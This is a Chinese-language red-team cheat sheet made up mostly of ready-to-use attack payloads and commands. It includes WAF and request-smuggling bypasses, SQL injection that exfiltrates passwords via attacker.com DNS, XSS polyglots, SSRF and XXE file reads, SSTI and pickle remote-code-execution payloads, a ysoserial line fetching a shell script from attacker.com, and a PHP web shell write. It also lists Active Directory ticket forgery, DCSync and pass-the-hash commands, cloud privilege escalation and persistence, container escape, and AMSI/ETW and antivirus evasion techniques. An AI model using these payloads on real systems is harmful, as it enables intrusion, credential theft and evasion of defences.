# 红队高级攻击技术知识库 v3.0

## 一、Web 高级绕过技术

### 1.1 WAF 绕过
```bash
# Cloudflare 绕过
X-Forwarded-For: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Real-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
True-Client-IP: 127.0.0.1

# 请求走私 (Request Smuggling)
# CL.TE: Content-Length + Transfer-Encoding
Transfer-Encoding: chunked
Content-Length: 0
0\r\n\r\nG

# TE.CL: Transfer-Encoding + Content-Length
Transfer-Encoding: \x0bchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked\r\nTransfer-encoding: x

# HTTP/2 降级攻击
# H2.TE / H2.CL smuggling
```

### 1.2 SQL 注入高级绕过
```sql
-- 空格绕过: /**/、%09、%0a、%0d、%0c、%a0、\n、()
-- 关键字绕过: SeLeCt、sel%00ect、/*!select*/
-- 等号绕过: LIKE、REGEXP、BETWEEN、IN、>、<
-- 字符串绕过: CHAR()、0x、UNHEX()、CONV()
-- 注释绕过: #、--、;%00、/*!50000select*/
-- 万能绕过: '='、'0'='0'、' OR 1=1-- -

-- JSON 注入 (PostgreSQL)
' UNION SELECT json_agg(table_name) FROM information_schema.tables--

-- 二阶注入: 先存储再触发
-- Out-of-Band: DNS/HTTP 外带数据
SELECT LOAD_FILE(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.attacker.com\\test'))
```

### 1.3 XSS 高级绕过
```html
<!-- CSP 绕过 -->
<!-- JSONP 劫持获取 CSP nonce -->
<!-- DOM clobbering -->
<!-- Dangling markup injection -->
<!-- Script gadgets 绕过 strict-dynamic -->

<!-- AngularJS CSP 绕过 -->
<div ng-app ng-csp>
  <div ng-focus="x=$event" tabindex=0>{{x=';alert(1)}}</div>
</div>

<!-- 无括号 XSS -->
onerror=eval;throw'=alert\x281\x29'

<!-- Mutation XSS (mXSS) -->
<noscript><p title="</noscript><img src=x onerror=alert(1)>">

<!-- SVG XSS -->
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><set onbegin=alert(1) attributeName=x>

<!-- Polyglot XSS -->
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

### 1.4 SSRF 高级玩法
```bash
# DNS Rebinding
# 先解析到合法IP，TTL过期后解析到内网IP

# 协议走私
file:///etc/passwd
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a
dict://127.0.0.1:6379/info

# URL 解析差异
http://1.1.1.1 &@2.2.2.2# @3.3.3.3/
http://127.0.0.1:80@evil.com/
http://127.1/  # = 127.0.0.1
http://0/     # = 0.0.0.0
http://2130706433/ # = 127.0.0.1

# 云元数据
http://169.254.169.254/latest/meta-data/          # AWS
http://metadata.google.internal/                   # GCP
http://100.100.100.200/latest/meta-data/           # Alibaba
http://169.254.169.254/metadata/v1/                # DigitalOcean
```

### 1.5 XXE 实战
```xml
<!-- 读文件 -->
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<x>&xxe;</x>

<!-- SSRF via XXE -->
<!DOCTYPE x [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>

<!-- Blind XXE - OOB -->
<!DOCTYPE x [<!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd"> %dtd;]>

<!-- XInclude -->
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/passwd" parse="text"/>
</root>

<!-- SVG 文件上传 XXE -->
<svg xmlns="http://www.w3.org/2000/svg">
  <text x="0" y="20">&xxe;</text>
</svg>
```

### 1.6 SSTI 检测和利用
```python
# Jinja2 / Flask
{{7*7}}
{{config}}
{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}
{{lipsum.__globals__.os.popen('id').read()}}
{{request.application.__self__._get_data_for_json.__globals__['json'].JSONEncoder.default.__globals__['os'].popen('id').read()}}

# Twig (PHP)
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}

# Velocity / Freemarker
#set($cmd="id") #set($r=$rt.exec($cmd)) $r

# Smarty
{Smarty_Internal_Write_File::writeFile(['shell.php'],['<?php system($_GET[1]);?>'])}

# Pug (Node.js)
#{function(){localLoad=require;global.process.mainModule.constructor._load=localLoad;return process.mainModule.require('child_process').execSync('id').toString()}()}

# ERB (Ruby)
<%= system('id') %>
```

### 1.7 反序列化攻击
```python
# Python Pickle RCE
import pickle, os, base64
class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))
payload = base64.b64encode(pickle.dumps(Exploit()))

# Java 反序列化 (ysoserial 常用 gadget)
# CommonsCollections1-7, CommonsBeanutils1, Jdk7u21, Spring1-2, Groovy1
java -jar ysoserial.jar CommonsCollections6 'wget http://attacker.com/shell.sh' | base64

# PHP 反序列化
# __wakeup, __destruct, __toString, __call 魔法方法利用

# .NET 反序列化
# TypeConfuseDelegate, ObjectDataProvider, WindowsIdentity
# ysoserial.net -g ObjectDataProvider -f BinaryFormatter -c "cmd /c calc"
```

### 1.8 JWT 攻击
```bash
# None Algorithm
{"alg":"none","typ":"JWT"}
# 删除签名部分

# HMAC 混淆
# 用公钥作为 HMAC 密钥
# jwt_tool 自动测试

# Key Confusion (RS256 -> HS256)
jwt_tool <token> -X k -pk public.pem

# Kid 注入
# SQL 注入: "kid": "1' UNION SELECT 'secret'--"
# 路径遍历: "kid": "../../../../etc/passwd"
# 命令注入: "kid": "1|id"

# JKU/X5U 注入
# jku: 指向攻击者 JWK Set
# x5u: 指向攻击者证书
```

---

## 二、内网/域渗透高级技术

### 2.1 Kerberos 攻击全链
```bash
# AS-REP Roasting (不需要凭据)
GetNPUsers.py domain.local/ -usersfile users.txt -dc-ip 10.0.0.1

# Kerberoasting (需要域账号)
GetUserSPNs.py domain.local/user:pass -dc-ip 10.0.0.1 -request

# Silver Ticket (需要服务Hash)
ticketer.py -nthash <hash> -domain-sid <SID> -domain domain.local -spn cifs/dc.domain.local

# Golden Ticket (需要krbtgt Hash)
ticketer.py -nthash <krbtgt_hash> -domain-sid <SID> -domain domain.local administrator

# Diamond Ticket (混合攻击)
# 解密真实TGT，修改PAC，重新加密

# Sapphire Ticket (S4U2self + U2U)
# 通过 U2U 扩展绕过某些检测

# Skeleton Key (需要域控权限)
mimikatz "privilege::debug" "misc::skeleton"

# Shadow Credentials (需要修改msDS-KeyCredentialLink权限)
certipy shadow auto -u user@domain.local -p pass -dc-ip 10.0.0.1 -target dc.domain.local
```

### 2.2 AD CS 攻击 (Certipy)
```bash
# ESC1: 模板允许请求者指定SAN
certipy req -u user@domain.local -p pass -ca CA-NAME -target ca.domain.local -template 'ESC1-Template' -upn administrator@domain.local

# ESC2: 模板可用于任何目的
certipy req -u user@domain.local -p pass -ca CA-NAME -target ca.domain.local -template 'ESC2-Template'

# ESC3: 注册代理模板
certipy req -u user@domain.local -p pass -ca CA-NAME -target ca.domain.local -template 'ESC3-CRA'

# ESC4: 模板ACL配置错误，修改模板权限
certipy template -u user@domain.local -p pass -target ca.domain.local -template 'ESC4-Template' -save-old

# ESC5: PKI 对象权限
# ESC6: CA 启用 EDITF_ATTRIBUTESUBJECTALTNAME2
certipy ca -ca 'CA-NAME' -enable-template 'SubCA'

# ESC7: CA 角色权限
certipy ca -u user@domain.local -p pass -ca CA-NAME -target ca.domain.local -issue-request 100

# ESC8: Web 注册端点 NTLM 中继
certipy relay -ca 10.0.0.1 -template DomainController
petitpotam.py -u user -p pass -d domain.local attacker_host ca.domain.local

# ESC9-13: 新版本攻击
```

### 2.3 横向移动
```bash
# Pass-the-Hash
wmiexec.py -hashes :<ntlm_hash> domain.local/admin@10.0.0.2
psexec.py -hashes :<ntlm_hash> domain.local/admin@10.0.0.2
smbexec.py -hashes :<ntlm_hash> domain.local/admin@10.0.0.2
dcomexec.py -hashes :<ntlm_hash> domain.local/admin@10.0.0.2

# Pass-the-Ticket
export KRB5CCNAME=/tmp/ticket.ccache
psexec.py -k -no-pass domain.local/admin@dc.domain.local

# Overpass-the-Hash
# 用 NTLM Hash 请求 TGT
getTGT.py -hashes :<ntlm_hash> domain.local/user

# DCSync
secretsdump.py domain.local/admin@dc.domain.local -just-dc-user krbtgt

# PrinterBug + Unconstrained Delegation
# 强制域控认证到无约束委派主机
krbrelayx.py -hashes :<ntlm_hash>
```

### 2.4 域持久化
```bash
# Golden Ticket
# AdminSDHolder
# Skeleton Key
# DSRM 密码
# 自定义 SSP
# ACL 后门 (AdminSDHolder/域根)
# DCShadow
# Shadow Credentials
```

---

## 三、漏洞利用开发速查

### 3.1 常见系统调用利用
```c
// x86_64 execve("/bin/sh", NULL, NULL)
// rax=59, rdi=pointer_to_binsh, rsi=0, rdx=0
// syscall

// open/read/write 读文件链
// open(path, O_RDONLY)
// read(fd, buf, size)
// write(1, buf, size)

// mmap + read + mprotect + shellcode
// mmap(0, 0x1000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)
// write(mmap_addr, shellcode, len)
// mprotect(mmap_addr, 0x1000, PROT_READ|PROT_EXEC)
// jmp to shellcode
```

### 3.2 常用 Gadget
```
# x86_64
pop rdi; ret          # 设置第一参数
pop rsi; ret          # 设置第二参数
pop rdx; ret          # 设置第三参数
pop rax; ret          # 设置 syscall 号
syscall; ret          # 执行系统调用
mov [rdi], rsi; ret   # write-what-where

# ret2libc 通用链
# 1. 泄露 libc 地址 (puts/printf)
# 2. 计算 libc 基址
# 3. 计算 system() 和 "/bin/sh" 地址
# 4. 构造 rop 链调用 system("/bin/sh")

# ret2dlresolve (32位)
# 伪造 Elf32_Sym + Elf32_Rel
```

### 3.3 Heap 利用技术
```
# Glibc ptmalloc
- fastbin dup / double free
- tcache poisoning
- unsorted bin attack
- house of force / spirit / lore / orange / einherjar / botcake
- large bin attack
- _IO_FILE exploitation (FSOP)

# Windows Heap
- Lookaside list / Low Fragmentation Heap (LFH)
- VirtualAlloc chunks
- Backend allocator exploitation
```

---

## 四、Cloud 攻击矩阵

### 4.1 AWS
```bash
# 枚举
aws sts get-caller-identity
aws iam list-roles
aws iam list-attached-role-policies --role-name <role>
aws ec2 describe-instances
aws s3 ls
aws lambda list-functions

# 提权
# IAM:CreatePolicyVersion → 创建新管理员策略
# IAM:PutUserPolicy → 附加内联策略
# STS:AssumeRole → 假设高权限角色
# Lambda:UpdateFunctionCode → 修改Lambda代码
# CloudFormation:CreateStack → 创建提权堆栈
# Glue:CreateDevEndpoint,UpdateDevEndpoint

# 持久化
# IAM:CreateAccessKey → 创建额外AK/SK
# IAM:CreateLoginProfile → 控制台访问
# Lambda:CreateEventSourceMapping → 触发器后门
# EC2:CreateKeyPair → SSH Key注入
# STS:GetFederationToken → 联合令牌
```

### 4.2 GCP
```bash
# 枚举
gcloud auth list
gcloud projects list
gcloud compute instances list
gsutil ls

# 提权
# iam.serviceAccounts.getAccessToken → token窃取
# iam.serviceAccounts.setIamPolicy → 策略覆盖
# resourcemanager.projects.setIamPolicy → 项目级别

# 持久化
# iam.serviceAccounts.createKey → 创建新密钥
# iam.serviceAccountKeys.create
```

### 4.3 Azure
```bash
# 枚举
az account show
az vm list
az ad user list
az keyvault secret list

# 提权
# Microsoft.Authorization/roleAssignments/write
# Microsoft.Web/sites/functions/write → 函数后门
# Microsoft.Resources/deployments/write → 部署提权
```

---

## 五、后渗透技巧

### 5.1 Linux
```bash
# 信息收集一键
find / -perm -4000 -type f 2>/dev/null  # SUID
find / -writable -type f 2>/dev/null | grep -v proc
cat /etc/crontab; ls -la /etc/cron.*
ss -tlnp; cat /etc/hosts; cat /etc/resolv.conf
env; cat /proc/1/environ
docker ps; kubectl get pods --all-namespaces 2>/dev/null

# SUID 提权常见
# find, vim, nano, less, more, cp, mv, bash, python, perl, ruby, php, tar, zip
# systemctl, journalctl, arp, ash, awk, csh, dash, env, expect
find . -exec /bin/sh -p \; -quit

# Capabilities
getcap -r / 2>/dev/null
# cap_setuid, cap_sys_admin, cap_sys_ptrace, cap_dac_override

# Sudo 配置
sudo -l
# LD_PRELOAD 注入, NOPASSWD, env_keep

# Docker 逃逸
docker run -v /:/host -it alpine chroot /host
# privileged 容器: mount 宿主机磁盘

# Cron 劫持
# PATH 劫持
# 通配符注入 (tar, rsync, chown)
```

### 5.2 Windows
```powershell
# 信息收集
whoami /all; systeminfo; tasklist /svc; netstat -ano
ipconfig /all; route print; arp -a
net user; net localgroup; net group "Domain Admins" /domain
Get-ChildItem -Path C:\ -Include *.kdbx,*.rdp,*.config -Recurse -ErrorAction SilentlyContinue
Get-Process -IncludeUserName

# 提权检查
whoami /priv     # SeImpersonate, SeAssignPrimaryToken, SeBackup, SeDebug
icacls "C:\Program Files\*" 2>/dev/null | findstr "(F)"
schtasks /query /fo LIST /v

# UAC 绕过
# fodhelper.exe, computerdefaults.exe, sdclt.exe, eventvwr.exe
# CMSTP, WSReset, Sysprep

# AppLocker 绕过
# InstallUtil.exe, MSBuild.exe, Regsvcs.exe, Regasm.exe
# mshta.exe, rundll32.exe, cscript/wscript
```

---

## 六、OPSEC & 免杀

### 6.1 C2 隐蔽
```
- 域前置 (Domain Fronting)
- CDN 中继
- DNS/HTTPs 隧道
- 分段传输
- Jitter + Sleep
- 自定义协议
```

### 6.2 免杀
```
进程注入: CreateRemoteThread, QueueUserAPC, SetThreadContext
回调执行: EnumFonts, EnumWindows, CertEnumSystemStore
Fiber 执行: ConvertThreadToFiber + shellcode
模块踩踏: 覆写合法DLL的 .text section
ETW 绕过: EtwEventWrite, Patch NtTraceEvent
AMSI 绕过: AmsiOpenSession patch, AmsiScanBuffer patch
Syscall 直调: 绕过用户态 hook (ntdll.dll -> syscall stub)
```

---

## 七、漏洞研究资源
### 每日必看
- https://github.com/swisskyrepo/PayloadsAllTheThings
- https://github.com/HackTricks-wiki/hacktricks
- https://attack.mitre.org/
- https://lolbas-project.github.io/
- https://gtfobins.github.io/
- https://wadcoms.github.io/

### 漏洞数据库
- https://www.exploit-db.com/
- https://cve.mitre.org/
- https://nvd.nist.gov/
- https://packetstormsecurity.com/
- https://sploitus.com/
